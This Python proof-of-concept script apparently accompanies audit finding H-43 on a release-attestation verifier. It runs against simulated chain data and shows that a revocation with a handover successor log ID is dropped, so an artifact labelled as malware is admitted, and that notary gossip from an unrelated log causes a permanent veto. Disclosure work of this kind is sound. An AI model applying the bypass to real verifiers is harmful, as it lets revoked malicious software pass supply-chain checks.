#!/usr/bin/env python3
"""PoC for H-43 [HIGH] — Class I (Part 1 Release Gossip Handover Bypass & Part 2a
Unscoped Notary Gossip Permanent Non-Reinstatable Veto) + Class II (Part 2b Spec
Omissions for cross-network, malformed, & 0x0b-compromised gossip) on unmodified bff37882.
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
RT_GENESIS = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H43:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H43-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=748000, update_height=748100, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(operator_min_depth=6, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    kr_o, kr_rel, kr_seal = _kp("rel-o"), _kp("rel-key"), _kp("rel-seal")
    kn_o, kn_not, kn_seal = _kp("not-o"), _kp("not-key"), _kp("not-seal")
    k_stranger = _kp("stranger")

    r_reg = {"txid": _h32("rel-fu"), "vout": 0}
    n_reg = {"txid": _h32("not-fu"), "vout": 0}
    _add_name(ch, "id/reliss", r_reg, kr_o["owner_pol"], {"link": {"release": kr_rel["xonly"]}})
    _add_name(ch, "id/notary", n_reg, kn_o["owner_pol"], {"link": {"notary": kn_not["xonly"]}})

    r_pin = {"name": "id/reliss", "owner_policy": kr_o["owner_pol"], "registration": r_reg, "role_policy": {"m": 1, "pks": [kr_rel["xonly"]]}}
    n_pin = {"name": "id/notary", "owner_policy": kn_o["owner_pol"], "registration": n_reg, "role_policy": {"m": 1, "pks": [kn_not["xonly"]]}}

    art_id = {"digest": _h32("malware-pkg"), "scheme": "sha256"}
    target_id = sl.artifact_target_id(art_id)

    # Release issuer log L_0: cp1 (seq=1, non-terminal, matured at 749000),
    # cp2 (seq=2, terminal handover, MATURING at 749998 depth=3 < 6!), L_1 seq=1 in mempool!
    rgen_tx = _h32("rel-gen")
    _add_tx(ch, rgen_tx, 748900, {"0": {"script_pubkey_hex": kr_seal["p2wpkh_spk"], "value_sat": 1000}})
    rgen_op = {"txid": rgen_tx, "vout": 0}
    rlid0 = sl.compute_log_id("main", GENESIS, "release", "id/reliss", r_reg, rgen_op)

    rel_env = sl.sign_envelope(
        {
            "artifact_identity": art_id,
            "genesis": GENESIS,
            "issuer": r_pin,
            "lifecycle": "log_tracked",
            "log_id": rlid0,
            "network": "main",
            "product_id": "acme/agent",
            "release_seq": 1,
            "released_at": ch["block_times"]["749000"],
            "target_sha256": target_id,
            "type": "seallink-release/1",
            "version_str": "1.0.0",
        },
        [kr_rel["sk"]],
    )
    rel_id = sl.object_id(rel_env["payload"])
    rel_leaf = sl.log_entry_digest(0x01, sl.content_addr(rel_env))
    rbroot, rbpfs = sl.build_log_batch_root([rel_leaf])

    rcp1_p = {
        "batch_count": 1, "batch_root": rbroot, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": rgen_op, "issuer": r_pin, "log_id": rlid0, "network": "main",
        "next_log_policy": kr_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": rgen_op,
        "role": "release", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    rcp1 = sl.sign_envelope(rcp1_p, [kr_rel["sk"]])
    rcp1_tx = _h32("rcp1-tx")
    ch["txs"][rgen_tx]["outputs"]["0"]["spent_by_txid"] = rcp1_tx

    # Maturing terminal handover cp2 at h=749998 (depth=3 < 6) spending (rcp1_tx, 1)
    rc1_leaf = sl.ckpt_leaf(1, sl.checkpoint_state_id(rcp1_p))
    rcp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([rc1_leaf]).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": rgen_op, "handover_next_policy": kr_seal["owner_pol"], "handover_next_vout": 1,
        "issuer": r_pin, "log_id": rlid0, "network": "main", "prev_checkpoint_id": sl.checkpoint_state_id(rcp1_p),
        "prev_log_outpoint": {"txid": rcp1_tx, "vout": 1}, "role": "release", "seq": 2, "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    rcp2 = sl.sign_envelope(rcp2_p, [kr_rel["sk"]])
    rcp2_tx = _h32("rcp2-term-maturing")
    _add_tx(
        ch, rcp1_tx, 749000,
        {"1": {"script_pubkey_hex": kr_seal["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": rcp2_tx}},
        inputs=[_w_input(ch, rgen_tx, 0, key_info=kr_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(rcp1)).hex(),
    )
    _add_tx(
        ch, rcp2_tx, 749998,  # depth = 3 < operator_min_depth = 6 (maturing grace window!)
        {"1": {"script_pubkey_hex": kr_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, rcp1_tx, 1, key_info=kr_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(rcp2)).hex(),
    )
    rlid1 = sl.compute_log_id(
        "main", GENESIS, "release", "id/reliss", r_reg, {"txid": rcp2_tx, "vout": 1},
        predecessor_log_id=rlid0, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )

    # Notary log L_prod: cp1 issues artifact-notarization, cp2 revokes target (state_seq=1), cp3 reinstates target (state_seq=2)!
    ngen_tx = _h32("not-gen")
    _add_tx(ch, ngen_tx, 748900, {"0": {"script_pubkey_hex": kn_seal["p2wpkh_spk"], "value_sat": 1000}})
    ngen_op = {"txid": ngen_tx, "vout": 0}
    nlid_prod = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, ngen_op)

    n_act = sl.sign_envelope(
        {
            "act_kind": "artifact-notarization",
            "attested_at": ch["block_times"]["749000"],
            "details": {
                "artifact_identity": art_id,
                "claims": [{"claim_id": "seallink/clean", "verdict": "pass"}],
                "kind": "artifact-notarization",
            },
            "genesis": GENESIS,
            "lifecycle": "log_tracked",
            "log_id": nlid_prod,
            "network": "main",
            "notary": n_pin,
            "target_sha256": target_id,
            "tip_hash": _bh(749000),
            "tip_height": 749000,
            "type": "seallink-notary/1",
        },
        [kn_not["sk"]],
    )
    act_id = sl.object_id(n_act["payload"])
    act_leaf = sl.log_entry_digest(0x01, sl.content_addr(n_act))
    nbroot, nbpfs = sl.build_log_batch_root([act_leaf])

    # Build L_prod seq=1 (issue) -> seq=2 (reinstated target at state_seq=2!)
    t_rev_prod = sl.sign_envelope(
        {
            "denial_key": f"target:{target_id}|*", "genesis": GENESIS, "issued_at": ch["block_times"]["749010"],
            "issuer": n_pin, "log_id": nlid_prod, "network": "main", "reason_code": "false-alarm",
            "role": "notary", "state_seq": 1, "type": "seallink-log-revocation/1",
        },
        [kn_not["sk"]],
    )
    t_reinst_prod = sl.sign_envelope(
        {
            "denial_key": f"target:{target_id}|*", "genesis": GENESIS, "issued_at": ch["block_times"]["749020"],
            "issuer": n_pin, "log_id": nlid_prod, "network": "main",
            "prev_record_id": sl.content_addr(t_rev_prod), "reason_code": "cleared",
            "role": "notary", "state_seq": 2, "type": "seallink-log-reinstatement/1",
        },
        [kn_not["sk"]],
    )
    n_kv = {f"target:{target_id}|*": sl.content_addr(t_reinst_prod)}
    ncp1_p = {
        "batch_count": 1, "batch_root": nbroot, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.smt_root(n_kv), "genesis": GENESIS,
        "genesis_seal_outpoint": ngen_op, "issuer": n_pin, "log_id": nlid_prod, "network": "main",
        "next_log_policy": kn_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": ngen_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    ncp1 = sl.sign_envelope(ncp1_p, [kn_not["sk"]])
    ncp1_tx = _h32("ncp1-tx")
    ch["txs"][ngen_tx]["outputs"]["0"]["spent_by_txid"] = ncp1_tx
    _add_tx(
        ch, ncp1_tx, 749000,
        {"1": {"script_pubkey_hex": kn_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, ngen_tx, 0, key_info=kn_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(ncp1)).hex(),
    )

    ticket = {
        "artifact_identity": art_id,
        "genesis": GENESIS,
        "network": "main",
        "notarizations": [
            {
                "act_smt_proof": sl.smt_prove(n_kv, f"act:{act_id}|*"),
                "batch_proof": nbpfs[act_leaf],
                "checkpoint": ncp1,
                "checkpoint_txid": ncp1_tx,
                "notary_act": n_act,
                "target_smt_proof": sl.smt_prove(n_kv, f"target:{target_id}|*"),
                "target_state_record": t_reinst_prod,
            }
        ],
        "release": rel_env,
        "release_batch_proof": rbpfs[rel_leaf],
        "release_checkpoint": rcp1,
        "release_checkpoint_txid": rcp1_tx,
        "release_smt_proof": sl.smt_prove({}, f"rel:{rel_id}|*"),
        "target_sha256": target_id,
        "type": "seallink-ticket/1",
    }
    policy = {
        "allow_reinstatement": True,
        "mode": "standard",
        "quorum_m": 1,
        "require_release": True,
        "required_claims": ["seallink/clean"],
        "trusted_notaries": [{"log_id": nlid_prod, "notary_pin": {"name": "id/notary", "registration": n_reg}}],
        "trusted_release_issuers": [
            {
                "allowed_product_prefixes": ["acme/"],
                "issuer_pin": {"name": "id/reliss", "registration": r_reg},
                "log_id": rlid0,
            }
        ],
    }

    # Baseline check: without gossip, ticket ADMITS (rcp1 is accepted during rcp2's maturation window!)
    r_base = v.verify_artifact_ticket(ticket, policy, _clean_ch(ch))
    assert r_base.verdict == "ADMIT", r_base

    # =========================================================================
    # EXPLOIT 1 (CLASS I): Release issuer R signs provisional gossip revocation
    # targeting rel:<rel_id>|* under immediate handover successor log_id = rlid1
    # while rcp2 (terminal) is maturing! verify_artifact_ticket L16809 DROPS IT -> ADMITS MALWARE!
    # =========================================================================
    gossip_rel_l1 = sl.sign_envelope(
        {
            "denial_key": f"rel:{rel_id}|*",
            "genesis": GENESIS,
            "issued_at": ch["now"] - 10,
            "issuer": r_pin,
            "log_id": rlid1,  # Handover successor epoch L_1!
            "network": "main",
            "reason_code": "malware-backdoor",
            "role": "release",
            "state_seq": 1,
            "type": "seallink-log-revocation/1",
        },
        [kr_rel["sk"]],
    )
    r_exp1 = v.verify_artifact_ticket(ticket, policy, _clean_ch(ch), provisional_revocations=[gossip_rel_l1])
    assert r_exp1.verdict == "ADMIT", f"Expected release gossip handover bypass ADMIT, got {r_exp1}"

    # NEGATIVE CONTROL 1: Exact same release gossip carrying log_id = rlid0 REFUSES ARTIFACT_POLICY_DENIED!
    gossip_rel_l0 = sl.sign_envelope({**gossip_rel_l1["payload"], "log_id": rlid0}, [kr_rel["sk"]])
    r_nc1 = v.verify_artifact_ticket(ticket, policy, _clean_ch(ch), provisional_revocations=[gossip_rel_l0])
    assert (r_nc1.verdict, r_nc1.refusal_code) == ("REFUSE", "ARTIFACT_POLICY_DENIED"), r_nc1
    print("[PASS] H-43 Exploit 1 + Neg Control 1 (CLASS I): Release gossip with handover log_id=L_1 during maturation was DROPPED (ADMITS malware!), while log_id=L_0 REFUSES ARTIFACT_POLICY_DENIED!")

    # =========================================================================
    # EXPLOIT 2a (CLASS I): Unscoped notary gossip from unrelated log L_other
    # permanently vetoes target_id EVEN WHEN L_prod has a higher reinstatement state_seq=2 > 1!
    # =========================================================================
    nlid_other = _h32("unrelated-staging-notary-log")
    gossip_not_other = sl.sign_envelope(
        {
            "denial_key": f"target:{target_id}|*",
            "genesis": GENESIS,
            "issued_at": ch["now"] - 10,
            "issuer": n_pin,
            "log_id": nlid_other,  # Unrelated secondary/staging log != L_prod!
            "network": "main",
            "reason_code": "staging-test",
            "role": "notary",
            "state_seq": 1,  # Lower than L_prod's reinstatement state_seq=2!
            "type": "seallink-log-revocation/1",
        },
        [kn_not["sk"]],
    )
    r_exp2a = v.verify_artifact_ticket(ticket, policy, _clean_ch(ch), provisional_revocations=[gossip_not_other])
    assert (r_exp2a.verdict, r_exp2a.refusal_code) == ("REFUSE", "ARTIFACT_POLICY_DENIED"), r_exp2a

    # NEGATIVE CONTROL 2a: Same gossip on L_prod (state_seq=1) IS cleanly superseded by L_prod's state_seq=2 reinstatement -> ADMIT!
    gossip_not_prod = sl.sign_envelope({**gossip_not_other["payload"], "log_id": nlid_prod}, [kn_not["sk"]])
    r_nc2a = v.verify_artifact_ticket(ticket, policy, _clean_ch(ch), provisional_revocations=[gossip_not_prod])
    assert r_nc2a.verdict == "ADMIT", r_nc2a
    print("[PASS] H-43 Exploit 2a + Neg Control 2a (CLASS I): Notary gossip from unrelated L_other (state_seq=1) permanently vetoes despite L_prod reinstatement (state_seq=2); same gossip on L_prod is superseded (ADMIT)!")

    # =========================================================================
    # PART 2b (CLASS II SPEC OMISSIONS): tools/ defends against cross-network,
    # malformed/stranger-signed, & 0x0b-compromised gossip (ignoring without DoS)
    # even though PROFILE-artifact-v1 §2 L30 omits explicit requirements!
    # =========================================================================
    gossip_cross_net = sl.sign_envelope(
        {**gossip_rel_l0["payload"], "network": "regtest", "genesis": RT_GENESIS}, [kr_rel["sk"]]
    )
    gossip_stranger = sl.sign_envelope(gossip_rel_l0["payload"], [k_stranger["sk"]])
    gossip_malformed = {"bogus": "junk"}
    r_def = v.verify_artifact_ticket(
        ticket, policy, _clean_ch(ch),
        provisional_revocations=[gossip_cross_net, gossip_stranger, gossip_malformed],
    )
    assert r_def.verdict == "ADMIT", f"tools/ should ignore invalid/cross-net/stranger gossip, got {r_def}"
    print("[PASS] H-43 Part 2b (CLASS II SPEC OMISSIONS): tools/ ignores cross-network, stranger-signed, and malformed gossip (ADMIT), which PROFILE-artifact-v1 L30 omits!")
    print("ALL H-43 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
